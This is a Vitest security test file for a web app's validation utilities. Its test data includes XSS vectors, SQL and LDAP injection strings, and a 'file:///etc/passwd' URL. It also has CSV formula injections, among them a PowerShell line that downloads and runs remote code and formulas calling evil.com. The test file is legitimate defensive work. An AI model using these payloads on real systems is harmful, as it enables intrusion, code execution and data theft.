/**
 * Security-focused tests for validation utilities
 * Tests XSS prevention, CSV injection prevention, and input sanitization
 */

import { describe, it, expect, beforeEach, vi } from 'vitest';
import {
  validateInput,
  validateEmailEnhanced as validateEmail,
  validatePhoneEnhanced as validatePhone,
  validateUrl,
  sanitizeHtml,
  validateFileUpload,
  preventCsvInjection,
  ValidationResult
} from '../../../src/utils/validation';

// Mock logger to prevent actual logging during tests
vi.mock('../../../src/utils/logger', () => ({
  logger: {
    warn: vi.fn(),
    error: vi.fn(),
    info: vi.fn(),
    debug: vi.fn()
  }
}));

describe('Validation Security Tests', () => {
  beforeEach(() => {
    vi.clearAllMocks();
  });

  describe('XSS Prevention', () => {
    const xssPayloads = [
      '<script>alert("xss")</script>',
      '<img src="x" onerror="alert(1)">',
      '<svg onload="alert(1)">',
      '<iframe src="javascript:alert(1)"></iframe>',
      '<object data="javascript:alert(1)">',
      '<embed src="javascript:alert(1)">',
      '<link rel="stylesheet" href="javascript:alert(1)">',
      '<style>@import"javascript:alert(1)"</style>',
      '<meta http-equiv="refresh" content="0;url=javascript:alert(1)">',
      '<form action="javascript:alert(1)">',
      // Advanced XSS vectors
      '"><script>alert(String.fromCharCode(88,83,83))</script>',
      '\"><script>alert(\'XSS\')</script>',
      '\'><script>alert(document.cookie)</script>',
      'javascript:alert("XSS")',
      'vbscript:msgbox("XSS")',
      'onload=alert("XSS")',
      'onclick=alert("XSS")',
      // Encoded XSS attempts
      '%3Cscript%3Ealert%281%29%3C/script%3E',
      '&lt;script&gt;alert(1)&lt;/script&gt;',
      '&#60;script&#62;alert(1)&#60;/script&#62;'
    ];

    xssPayloads.forEach(payload => {
      it(`should prevent XSS attack: ${payload.substring(0, 30)}...`, () => {
        const result = validateInput(payload, { allowHtml: false });
        
        expect(result.isValid).toBe(false);
        expect(result.errors).toContain(
          expect.stringMatching(/potentially dangerous|html|script/i)
        );
      });

      it(`should sanitize XSS payload: ${payload.substring(0, 30)}...`, () => {
        const sanitized = sanitizeHtml(payload);
        
        expect(sanitized).not.toContain('<script');
        expect(sanitized).not.toContain('javascript:');
        expect(sanitized).not.toContain('vbscript:');
        expect(sanitized).not.toContain('onload=');
        expect(sanitized).not.toContain('onclick=');
        expect(sanitized).not.toContain('onerror=');
      });
    });

    it('should preserve safe HTML when explicitly allowed', () => {
      const safeHtml = '<p>This is a <strong>safe</strong> paragraph with <em>emphasis</em>.</p>';
      
      const result = validateInput(safeHtml, { allowHtml: true });
      
      expect(result.isValid).toBe(true);
      expect(result.sanitizedValue).toContain('<p>');
      expect(result.sanitizedValue).toContain('<strong>');
      expect(result.sanitizedValue).toContain('<em>');
    });

    it('should remove dangerous HTML even when HTML is allowed', () => {
      const dangerousHtml = '<p>Safe content</p><script>alert("xss")</script>';
      
      const result = validateInput(dangerousHtml, { allowHtml: true });
      
      expect(result.sanitizedValue).toContain('<p>');
      expect(result.sanitizedValue).not.toContain('<script');
    });
  });

  describe('CSV Injection Prevention', () => {
    const csvInjectionPayloads = [
      '=cmd|"/c calc"',
      '+cmd|"/c calc"',
      '-cmd|"/c calc"',
      '@SUM(1+1)*cmd|"/c calc"',
      '=1+1+cmd|"/c calc"',
      '=1+1*cmd|"/c calc"',
      '=SUM(A1:A2)*cmd|"/c calc"',
      // Advanced CSV injection vectors
      '=HYPERLINK("http://evil.com","Click here")',
      '=IMPORTXML("http://evil.com/malware.xml","//malware")',
      '=cmd|"/c powershell IEX(wget 0r.pe/p)"',
      // Tab and newline variations
      '=\tcmd|"/c calc"',
      '=\ncmd|"/c calc"',
      '=\rcmd|"/c calc"'
    ];

    csvInjectionPayloads.forEach(payload => {
      it(`should prevent CSV injection: ${payload.substring(0, 30)}...`, () => {
        const result = preventCsvInjection(payload);
        
        expect(result.isValid).toBe(false);
        expect(result.errors).toContain(
          expect.stringMatching(/csv injection|formula/i)
        );
      });
    });

    it('should allow safe CSV content', () => {
      const safeContent = 'Normal text content';
      
      const result = preventCsvInjection(safeContent);
      
      expect(result.isValid).toBe(true);
      expect(result.sanitizedValue).toBe(safeContent);
    });

    it('should sanitize CSV injection attempts', () => {
      const injection = '=cmd|"/c calc"';
      
      const result = preventCsvInjection(injection, { sanitize: true });
      
      expect(result.sanitizedValue).toBe('\'=cmd|"/c calc"'); // Prefixed with quote
    });
  });

  describe('File Upload Security', () => {
    const dangerousFileTypes = [
      { name: 'malware.exe', type: 'application/octet-stream' },
      { name: 'script.bat', type: 'application/x-msdos-program' },
      { name: 'virus.com', type: 'application/octet-stream' },
      { name: 'payload.scr', type: 'application/octet-stream' },
      { name: 'backdoor.pif', type: 'application/octet-stream' },
      { name: 'malicious.vbs', type: 'text/vbscript' },
      { name: 'trojan.js', type: 'application/javascript' },
      { name: 'worm.ps1', type: 'text/plain' },
      // Double extension attacks
      { name: 'document.pdf.exe', type: 'application/pdf' },
      { name: 'image.jpg.bat', type: 'image/jpeg' },
      // Null byte attacks
      { name: 'safe.txt\0.exe', type: 'text/plain' },
    ];

    dangerousFileTypes.forEach(file => {
      it(`should reject dangerous file: ${file.name}`, () => {
        const mockFile = {
          name: file.name,
          type: file.type,
          size: 1024
        };

        const result = validateFileUpload(mockFile);
        
        expect(result.isValid).toBe(false);
        expect(result.errors).toContain(
          expect.stringMatching(/file type|extension|dangerous/i)
        );
      });
    });

    it('should accept safe file types', () => {
      const safeFiles = [
        { name: 'document.pdf', type: 'application/pdf', size: 1024 },
        { name: 'image.jpg', type: 'image/jpeg', size: 2048 },
        { name: 'data.csv', type: 'text/csv', size: 512 },
        { name: 'presentation.pptx', type: 'application/vnd.openxmlformats-officedocument.presentationml.presentation', size: 4096 }
      ];

      safeFiles.forEach(file => {
        const result = validateFileUpload(file);
        expect(result.isValid).toBe(true);
      });
    });

    it('should enforce file size limits', () => {
      const oversizedFile = {
        name: 'large.pdf',
        type: 'application/pdf',
        size: 50 * 1024 * 1024 // 50MB - exceeds typical limit
      };

      const result = validateFileUpload(oversizedFile, { maxSize: 10 * 1024 * 1024 });
      
      expect(result.isValid).toBe(false);
      expect(result.errors).toContain(
        expect.stringMatching(/size|large|limit/i)
      );
    });

    it('should validate file name length', () => {
      const longFileName = 'a'.repeat(300) + '.pdf'; // Very long filename
      
      const mockFile = {
        name: longFileName,
        type: 'application/pdf',
        size: 1024
      };

      const result = validateFileUpload(mockFile);
      
      expect(result.isValid).toBe(false);
      expect(result.errors).toContain(
        expect.stringMatching(/filename.*long|length/i)
      );
    });
  });

  describe('Email Validation Security', () => {
    const maliciousEmails = [
      'test@example.com<script>alert(1)</script>',
      'user+<script>@domain.com',
      'test@domain.com"onclick="alert(1)',
      'user@domain.com\'onload="alert(1)',
      // LDAP injection attempts
      'user)(mail=*))(&(objectClass=*',
      'user@domain.com)(|(password=*))',
      // SQL injection in email
      'user@domain.com\'; DROP TABLE users; --',
      'admin@domain.com\' OR \'1\'=\'1',
    ];

    maliciousEmails.forEach(email => {
      it(`should reject malicious email: ${email.substring(0, 30)}...`, () => {
        const result = validateEmail(email);
        
        expect(result.isValid).toBe(false);
        expect(result.errors.length).toBeGreaterThan(0);
      });
    });

    it('should accept valid email addresses', () => {
      const validEmails = [
        'user@example.com',
        'test.email@domain.co.uk',
        'user+tag@example.org',
        'firstname.lastname@company.com'
      ];

      validEmails.forEach(email => {
        const result = validateEmail(email);
        expect(result.isValid).toBe(true);
      });
    });
  });

  describe('URL Validation Security', () => {
    const maliciousUrls = [
      'javascript:alert(1)',
      'vbscript:msgbox("xss")',
      'data:text/html,<script>alert(1)</script>',
      'file:///etc/passwd',
      'ftp://malicious.com/backdoor.exe',
      // Protocol confusion
      'httpsss://example.com',
      'http://example.com<script>alert(1)</script>',
      // Open redirect attempts
      'http://trusted.com@malicious.com',
      'http://trusted.com.malicious.com',
    ];

    maliciousUrls.forEach(url => {
      it(`should reject malicious URL: ${url.substring(0, 40)}...`, () => {
        const result = validateUrl(url);
        
        expect(result.isValid).toBe(false);
        expect(result.errors.length).toBeGreaterThan(0);
      });
    });

    it('should accept safe URLs', () => {
      const safeUrls = [
        'https://example.com',
        'http://subdomain.example.org/path?query=value',
        'https://www.example.com:8080/secure/path',
      ];

      safeUrls.forEach(url => {
        const result = validateUrl(url);
        expect(result.isValid).toBe(true);
      });
    });
  });

  describe('Phone Number Security', () => {
    const maliciousPhones = [
      '+1234567890<script>alert(1)</script>',
      '555-0123"onclick="alert(1)',
      '(555) 123-4567\'onload="alert(1)',
      // SQL injection attempts
      '555-0123\'; DROP TABLE contacts; --',
      '555-0123\' OR \'1\'=\'1\'--',
    ];

    maliciousPhones.forEach(phone => {
      it(`should reject malicious phone: ${phone.substring(0, 30)}...`, () => {
        const result = validatePhone(phone);
        
        expect(result.isValid).toBe(false);
        expect(result.errors.length).toBeGreaterThan(0);
      });
    });

    it('should accept valid phone numbers', () => {
      const validPhones = [
        '+1 (555) 123-4567',
        '555-123-4567',
        '+44 20 7946 0958',
        '(555) 123-4567'
      ];

      validPhones.forEach(phone => {
        const result = validatePhone(phone);
        expect(result.isValid).toBe(true);
      });
    });
  });

  describe('Input Length Validation', () => {
    it('should enforce maximum input lengths', () => {
      const veryLongInput = 'a'.repeat(10000); // Potential DoS attempt
      
      const result = validateInput(veryLongInput, { maxLength: 1000 });
      
      expect(result.isValid).toBe(false);
      expect(result.errors).toContain(
        expect.stringMatching(/length|long|limit/i)
      );
    });

    it('should allow inputs within length limits', () => {
      const normalInput = 'This is a normal length input';
      
      const result = validateInput(normalInput, { maxLength: 1000 });
      
      expect(result.isValid).toBe(true);
    });
  });

  describe('Character Set Validation', () => {
    const suspiciousCharacters = [
      '\x00', // Null byte
      '\x1f', // Control character
      '\x7f', // DEL character
      '\ufeff', // BOM
      '\u202e', // Right-to-Left Override
      '\u200b', // Zero-width space
    ];

    suspiciousCharacters.forEach((char, index) => {
      it(`should detect suspicious character at index ${index}`, () => {
        const inputWithSuspiciousChar = `normal text${char}more text`;
        
        const result = validateInput(inputWithSuspiciousChar, { strictCharacters: true });
        
        expect(result.isValid).toBe(false);
        expect(result.errors).toContain(
          expect.stringMatching(/character|invalid|suspicious/i)
        );
      });
    });
  });

  describe('Encoding Attack Prevention', () => {
    const encodingAttacks = [
      // URL encoding
      '%3Cscript%3Ealert%281%29%3C%2Fscript%3E',
      // HTML entity encoding
      '&#60;script&#62;alert(1)&#60;/script&#62;',
      // Unicode encoding
      '\\u003cscript\\u003ealert(1)\\u003c/script\\u003e',
      // Base64 (if decoded)
      'PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==', // <script>alert(1)</script>
    ];

    encodingAttacks.forEach((attack, index) => {
      it(`should handle encoded attack ${index + 1}`, () => {
        const result = validateInput(attack, { decodeBeforeValidation: true });
        
        // After decoding, should detect the malicious content
        if (result.isValid === false) {
          expect(result.errors.length).toBeGreaterThan(0);
        } else {
          // If valid, the sanitized value should be safe
          expect(result.sanitizedValue).not.toContain('<script');
        }
      });
    });
  });
});